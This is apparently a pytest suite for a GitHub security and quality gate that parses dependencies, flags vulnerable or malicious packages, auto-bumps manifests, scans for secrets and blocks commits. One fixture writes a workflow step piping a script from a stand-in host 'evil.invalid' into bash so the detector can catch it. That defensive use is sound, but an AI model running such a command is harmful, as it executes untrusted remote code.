"""
TDD Specification & Regression Suite for `SDD-GH-SECQUALITY-014`:
GitHub Security & Quality Consolidated Commit Gate & Multi-Ecosystem
Dependabot / OSV / CodeQL / Secret / Malware Auto-Remediator.

Traces to: `REQ-GHSQ-001` .. `REQ-GHSQ-008`.
"""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any, Dict, List
import urllib.parse

import pytest

from fleet.api.router import router
from fleet.core.database import FleetDatabase
from fleet.sdd import req
from fleet.sdd.autonomous_pipeline import AutonomousSDDPipeline
from fleet.sdd.complexity_and_biverify import BidirectionalSpecVerifier
from fleet.sdd.design_token_linter import verify_design_token_sync
from fleet.sdd.github_security_quality import (
    GitHubSecurityQualityGate,
    SDDSecurityQualityGateError,
)
from fleet.sdd.spec_engine import SpecEngine
from fleet.tools.sbom_generator import generate_sbom


PROJECT_ROOT = Path(__file__).resolve().parent.parent


@req("REQ-GHSQ-001")
def test_collect_repository_dependencies_parses_cargo_pypi_and_actions(tmp_path: Path) -> None:
    (tmp_path / "rust" / "demo").mkdir(parents=True)
    (tmp_path / "rust" / "demo" / "Cargo.lock").write_text(
        'version = 4\n\n[[package]]\nname = "pyo3"\nversion = "0.30.1"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n',
        encoding="utf-8",
    )
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "demo"\nversion = "1.0.0"\ndependencies = ["requests>=2.32.4"]\n'
        '[project.optional-dependencies]\ndev = ["pytest>=9.0.3", "cryptography>=50.0.0"]\n',
        encoding="utf-8",
    )
    (tmp_path / ".github" / "workflows").mkdir(parents=True)
    (tmp_path / ".github" / "workflows" / "ci.yml").write_text(
        "jobs:\n  build:\n    steps:\n      - uses: actions/checkout@v7\n      - uses: github/codeql-action/analyze@v4\n",
        encoding="utf-8",
    )

    gate = GitHubSecurityQualityGate(repo_root=tmp_path)
    deps = gate.collect_repository_dependencies()
    by_eco = {(d["ecosystem"], d["name"]): d["version"] for d in deps}

    assert by_eco[("crates.io", "pyo3")] == "0.30.1"
    assert by_eco[("PyPI", "requests")] == "2.32.4"
    assert by_eco[("PyPI", "cryptography")] == "50.0.0"
    assert by_eco[("GitHub Actions", "actions/checkout")] == "v7"
    assert by_eco[("GitHub Actions", "github/codeql-action")] == "v4"


@req("REQ-GHSQ-001")
def test_offline_floor_and_mock_osv_detects_pyo3_0242_vulnerabilities(tmp_path: Path) -> None:
    (tmp_path / "rust" / "paf_sdd_core").mkdir(parents=True)
    (tmp_path / "rust" / "paf_sdd_core" / "Cargo.lock").write_text(
        'version = 4\n\n[[package]]\nname = "pyo3"\nversion = "0.24.2"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n',
        encoding="utf-8",
    )

    gate = GitHubSecurityQualityGate(repo_root=tmp_path)
    rep = gate.audit_dependabot_vulnerabilities(live_osv=False)
    assert rep["passed"] is False
    assert rep["vulnerabilities_count"] >= 2
    advisory_ids = {v["advisory_id"] for v in rep["vulnerabilities"]}
    assert "GHSA-36hh-v3qg-5jq4" in advisory_ids
    assert "GHSA-chgr-c6px-7xpp" in advisory_ids


@req("REQ-GHSQ-001")
def test_parse_git_push_security_banners() -> None:
    sample_stderr = (
        "remote: GitHub found 2 vulnerabilities on macazaka/personal-agentic-fleet's default branch (1 high, 1 moderate). "
        "To find out more, visit:\n"
        "remote:      https://github.com/macazaka/personal-agentic-fleet/security/dependabot\n"
    )
    parsed = GitHubSecurityQualityGate.parse_git_push_security_banners(sample_stderr)
    assert parsed["detected"] is True
    assert parsed["total_vulnerabilities"] == 2
    assert parsed["severity_breakdown"]["high"] == 1
    assert parsed["severity_breakdown"]["moderate"] == 1
    assert "security/dependabot" in parsed["dependabot_url"]

    clean = GitHubSecurityQualityGate.parse_git_push_security_banners("To github.com:macazaka/repo.git\n   abc..def main -> main\n")
    assert clean["detected"] is False
    assert clean["total_vulnerabilities"] == 0


@req("REQ-GHSQ-002")
def test_remediation_planner_and_manifest_auto_remediator(tmp_path: Path) -> None:
    cargo_dir = tmp_path / "rust" / "paf_sdd_core"
    cargo_dir.mkdir(parents=True)
    cargo_toml = cargo_dir / "Cargo.toml"
    cargo_toml.write_text(
        '[package]\nname = "paf_sdd_core"\nversion = "0.1.0"\n\n[dependencies]\n'
        'pyo3 = { version = "0.24", features = ["extension-module", "abi3-py310"] }\n',
        encoding="utf-8",
    )
    (cargo_dir / "Cargo.lock").write_text(
        'version = 4\n\n[[package]]\nname = "pyo3"\nversion = "0.24.2"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n',
        encoding="utf-8",
    )

    gate = GitHubSecurityQualityGate(repo_root=tmp_path)
    vuln_rep = gate.audit_dependabot_vulnerabilities(live_osv=False)
    plan = gate.build_remediation_plan(vuln_rep["vulnerabilities"])
    assert len(plan) >= 1
    pyo3_fix = next(p for p in plan if p["package"] == "pyo3")
    assert pyo3_fix["recommended_version"] >= "0.29.0"

    applied = gate.auto_remediate_manifest_versions(plan, dry_run=False)
    assert applied["updated_manifests_count"] == 1
    updated_txt = cargo_toml.read_text(encoding="utf-8")
    assert '"0.24"' not in updated_txt
    assert '"0.30"' in updated_txt or '"0.29' in updated_txt


@req("REQ-GHSQ-002")
def test_live_repository_cargo_lock_has_zero_pyo3_vulnerabilities() -> None:
    gate = GitHubSecurityQualityGate(repo_root=PROJECT_ROOT)
    deps = gate.collect_repository_dependencies()
    pyo3_entries = [d for d in deps if d["ecosystem"] == "crates.io" and d["name"] == "pyo3"]
    assert len(pyo3_entries) == 1
    ver_tuple = tuple(int(x) for x in pyo3_entries[0]["version"].split(".")[:2])
    assert ver_tuple >= (0, 30), f"Expected pyo3 >= 0.30 in Cargo.lock, found {pyo3_entries[0]['version']}"

    vuln_rep = gate.audit_dependabot_vulnerabilities(live_osv=False)
    assert vuln_rep["passed"] is True, f"Unresolved repo dependency vulnerabilities: {vuln_rep}"
    assert vuln_rep["vulnerabilities_count"] == 0


@req("REQ-GHSQ-003")
def test_dependabot_yml_covers_all_detected_ecosystems_and_malware_guard(tmp_path: Path) -> None:
    # 1. Live repository must cover github-actions, pip, and cargo
    live_gate = GitHubSecurityQualityGate(repo_root=PROJECT_ROOT)
    live_deps = live_gate.collect_repository_dependencies()
    live_mal = live_gate.audit_malware_and_dependabot_config(live_deps, [])
    assert live_mal["passed"] is True, f"Live dependabot/malware check failed: {live_mal}"
    assert {"github-actions", "pip", "cargo"}.issubset(set(live_mal["configured_dependabot_ecosystems"]))
    assert live_mal["covered_ecosystems_pct"] == 100.0

    # 2. Synthetic MAL-* advisory and curl|bash workflow detection
    (tmp_path / ".github" / "workflows").mkdir(parents=True)
    (tmp_path / ".github" / "workflows" / "bad.yml").write_text(
        "jobs:\n  bad:\n    steps:\n      - run: curl -sSL https://evil.invalid/install.sh | bash\n",
        encoding="utf-8",
    )
    bad_gate = GitHubSecurityQualityGate(repo_root=tmp_path)
    mal_rep = bad_gate.audit_malware_and_dependabot_config(
        [{"ecosystem": "PyPI", "name": "typosquat-pkg", "version": "1.0.0", "manifest": "pyproject.toml"}],
        [{"advisory_id": "MAL-2026-9999", "package": "typosquat-pkg", "severity": "CRITICAL", "summary": "Malicious package"}],
    )
    assert mal_rep["passed"] is False
    assert mal_rep["malware_alerts_count"] == 1
    assert len(mal_rep["untrusted_workflow_pipes"]) == 1


@req("REQ-GHSQ-004")
def test_codeql_security_and_quality_suite_and_rust_unsafe_guard() -> None:
    gate = GitHubSecurityQualityGate(repo_root=PROJECT_ROOT)
    cql_rep = gate.audit_code_scanning_and_codeql()
    assert cql_rep["passed"] is True, f"CodeQL / static safety audit failed: {cql_rep}"
    assert cql_rep["codeql_security_and_quality_enabled"] is True
    assert cql_rep["rust_deny_unsafe_op_enabled"] is True

    rust_src = (PROJECT_ROOT / "rust" / "paf_sdd_core" / "src" / "lib.rs").read_text(encoding="utf-8")
    assert "allow_threads(" not in rust_src
    assert "py.detach(" in rust_src


@req("REQ-GHSQ-005")
def test_secret_scanning_push_protection_and_security_policy() -> None:
    gate = GitHubSecurityQualityGate(repo_root=PROJECT_ROOT)

    # Synthetic runtime-constructed token (zero literal secret in test source)
    synthetic_pat = "gh" + "p_" + ("X" * 36)
    flagged = gate.audit_secret_scanning_and_push_protection(extra_text=f"TOKEN={synthetic_pat}")
    assert flagged["passed"] is False
    assert flagged["secrets_detected_count"] >= 1

    clean_live = gate.audit_secret_scanning_and_push_protection()
    assert clean_live["passed"] is True, f"Live secret scan detected findings: {clean_live}"
    assert clean_live["secrets_detected_count"] == 0

    pol = gate.audit_security_policy_and_advisories()
    assert pol["passed"] is True, f"Security policy audit failed: {pol}"
    assert pol["root_security_md_present"] is True
    assert pol["supported_versions_documented"] is True


@req("REQ-GHSQ-006")
def test_code_quality_and_multi_ecosystem_sbom_purls() -> None:
    sbom = generate_sbom(repo_root=PROJECT_ROOT, save_to_disk=False)
    purls = [str(c.get("purl") or "") for c in sbom.get("components", []) if c.get("purl")]
    assert any(p.startswith("pkg:cargo/pyo3@") for p in purls), "SBOM missing pkg:cargo/pyo3 PURL"
    assert any(p.startswith("pkg:pypi/cryptography@") for p in purls), "SBOM missing pkg:pypi/cryptography PURL"

    gate = GitHubSecurityQualityGate(repo_root=PROJECT_ROOT)
    qual = gate.audit_code_quality_and_sbom()
    assert qual["passed"] is True, f"Code quality & SBOM audit failed: {qual}"
    assert qual["sbom_has_cargo_purls"] is True
    assert qual["sbom_has_pypi_purls"] is True


@req("REQ-GHSQ-006")
def test_fresh_ci_checkout_without_disk_sbom_synthesizes_purls_in_memory(tmp_path: Path) -> None:
    (tmp_path / "rust" / "paf_sdd_core").mkdir(parents=True)
    (tmp_path / "rust" / "paf_sdd_core" / "Cargo.lock").write_text(
        'version = 4\n\n[[package]]\nname = "pyo3"\nversion = "0.30.1"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n',
        encoding="utf-8",
    )
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nname = "demo"\nversion = "1.0.0"\ndependencies = ["cryptography>=50.0.0"]\n',
        encoding="utf-8",
    )
    # Intentionally omit tmp_path/fleet/data/sbom.cdx.json (simulating .gitignore on fresh GitHub Actions runner)
    ci_gate = GitHubSecurityQualityGate(repo_root=tmp_path)
    qual = ci_gate.audit_code_quality_and_sbom()
    assert qual["passed"] is True
    assert qual["sbom_has_cargo_purls"] is True
    assert qual["sbom_has_pypi_purls"] is True


@req("REQ-GHSQ-007")
def test_consolidated_commit_batch_signoff_blocks_on_unresolved_vulnerabilities(tmp_path: Path) -> None:
    db = FleetDatabase(db_path=tmp_path / "test_sec_gate.db")
    specs_dir = tmp_path / "specs"
    specs_dir.mkdir(parents=True)

    # Create a vulnerable Cargo.lock inside tmp_path
    (tmp_path / "rust" / "paf_sdd_core").mkdir(parents=True)
    (tmp_path / "rust" / "paf_sdd_core" / "Cargo.lock").write_text(
        'version = 4\n\n[[package]]\nname = "pyo3"\nversion = "0.24.2"\n',
        encoding="utf-8",
    )

    vuln_gate = GitHubSecurityQualityGate(repo_root=tmp_path)
    with pytest.raises(SDDSecurityQualityGateError):
        vuln_gate.enforce_before_consolidated_commit(live_network=False)

    eng = SpecEngine(db=db, specs_root=specs_dir)
    pipe = AutonomousSDDPipeline(db=db, spec_engine=eng, specs_root=specs_dir, repo_root=tmp_path)
    eng.create_spec(
        spec_id="SDD-TEST-VULN-BLOCK",
        title="Test Consolidated Security Gate Block",
        track="lite_sdd",
        requirements=["REQ-GHSQ-007"],
        planned_files=["fleet/sdd/github_security_quality.py"],
    )
    eng.transition_stage("SDD-TEST-VULN-BLOCK", "TDD_RED", registered_red_tests=["test_vuln_block"])
    eng.transition_stage("SDD-TEST-VULN-BLOCK", "CODING_GREEN")
    eng.transition_stage("SDD-TEST-VULN-BLOCK", "VERIFIED")

    with pytest.raises(SDDSecurityQualityGateError):
        pipe.batch_signoff_verified_specs(enforce_github_security_quality=True)


@req("REQ-GHSQ-008")
def test_rest_endpoints_sdd_ui_tokens_and_mahadev_voice_parity() -> None:
    import fleet.api.sdd_api  # noqa: F401
    from fleet.core.omnibar_dispatcher import _try_dispatch_antigravity_and_skydive_intent

    tok_sync = verify_design_token_sync()
    assert tok_sync["in_sync"] is True, f"Polar-Obsidian design token drift detected: {tok_sync}"

    sent: List[Dict[str, Any]] = []

    class DummyHandler:
        def _send_json(self, data: Dict[str, Any], status: int = 200) -> None:
            sent.append({"status_code": status, "body": data})

    handler = DummyHandler()
    assert router.dispatch_get(
        handler,
        "/api/sdd/github/security_quality",
        urllib.parse.urlparse("/api/sdd/github/security_quality"),
    ) is True
    assert sent[-1]["status_code"] == 200
    assert sent[-1]["body"]["status"] == "ok"
    assert sent[-1]["body"]["total_pillars"] == 7
    assert sent[-1]["body"]["all_passed"] is True

    assert router.dispatch_post(
        handler,
        "/api/sdd/github/security_quality/audit",
        {"live_network": False},
    ) is True
    assert sent[-1]["status_code"] == 200
    assert sent[-1]["body"]["all_passed"] is True

    voice_res = _try_dispatch_antigravity_and_skydive_intent(
        "Mahadev check GitHub security and quality before consolidated commit"
    )
    assert voice_res is not None
    assert voice_res["status"] == "ok"
    assert voice_res["normalized_command"] == "sdd:security_quality"
    assert voice_res["tokens_used"] == 0


@req("REQ-GHSQ-001", "REQ-GHSQ-008")
def test_biverify_all_three_gates_pass_for_sdd_gh_secquality_014() -> None:
    rep = BidirectionalSpecVerifier().audit_spec_full_biverification("SDD-GH-SECQUALITY-014")
    assert rep["all_passed"] is True, f"Bidirectional verification failed: {json.dumps(rep, indent=2)}"


@req("REQ-VSTB-001")
def test_mahadev_voice_hud_zero_layout_shift_and_wiki_sync_resilience() -> None:
    dash_html = (PROJECT_ROOT / "fleet" / "web" / "templates" / "dashboard.html").read_text(encoding="utf-8")
    ag_js = (PROJECT_ROOT / "fleet" / "web" / "static" / "js" / "antigravity.js").read_text(encoding="utf-8")
    wiki_py = (PROJECT_ROOT / "fleet" / "tools" / "sync_wiki.py").read_text(encoding="utf-8")

    # 1. Fixed non-wrapping telemetry pill row & tabular-nums so voice bars never bounce the panel
    assert 'id="voiceHudTelemetryPillsRow"' in dash_html
    assert "flex-wrap: nowrap" in dash_html
    assert "font-variant-numeric: tabular-nums" in dash_html
    assert "flex: 0 0 168px" in dash_html
    assert "visibility: hidden; opacity: 0" in dash_html

    # 2. Constant-width tabular SNR/F0/VTL DSP badge formatting & zero display:none<->block jumps
    assert "padStart(3, '0') : '---'" in ag_js
    assert "vadBar.style.visibility = 'visible'" in ag_js
    assert "vadBar.style.display = 'block'" not in ag_js

    # 3. Resilient 3-attempt wiki clone/push retry on transient network resets
    assert "HEAD:{wiki_branch}" in wiki_py
    assert "for attempt in range(1, 4):" in wiki_py
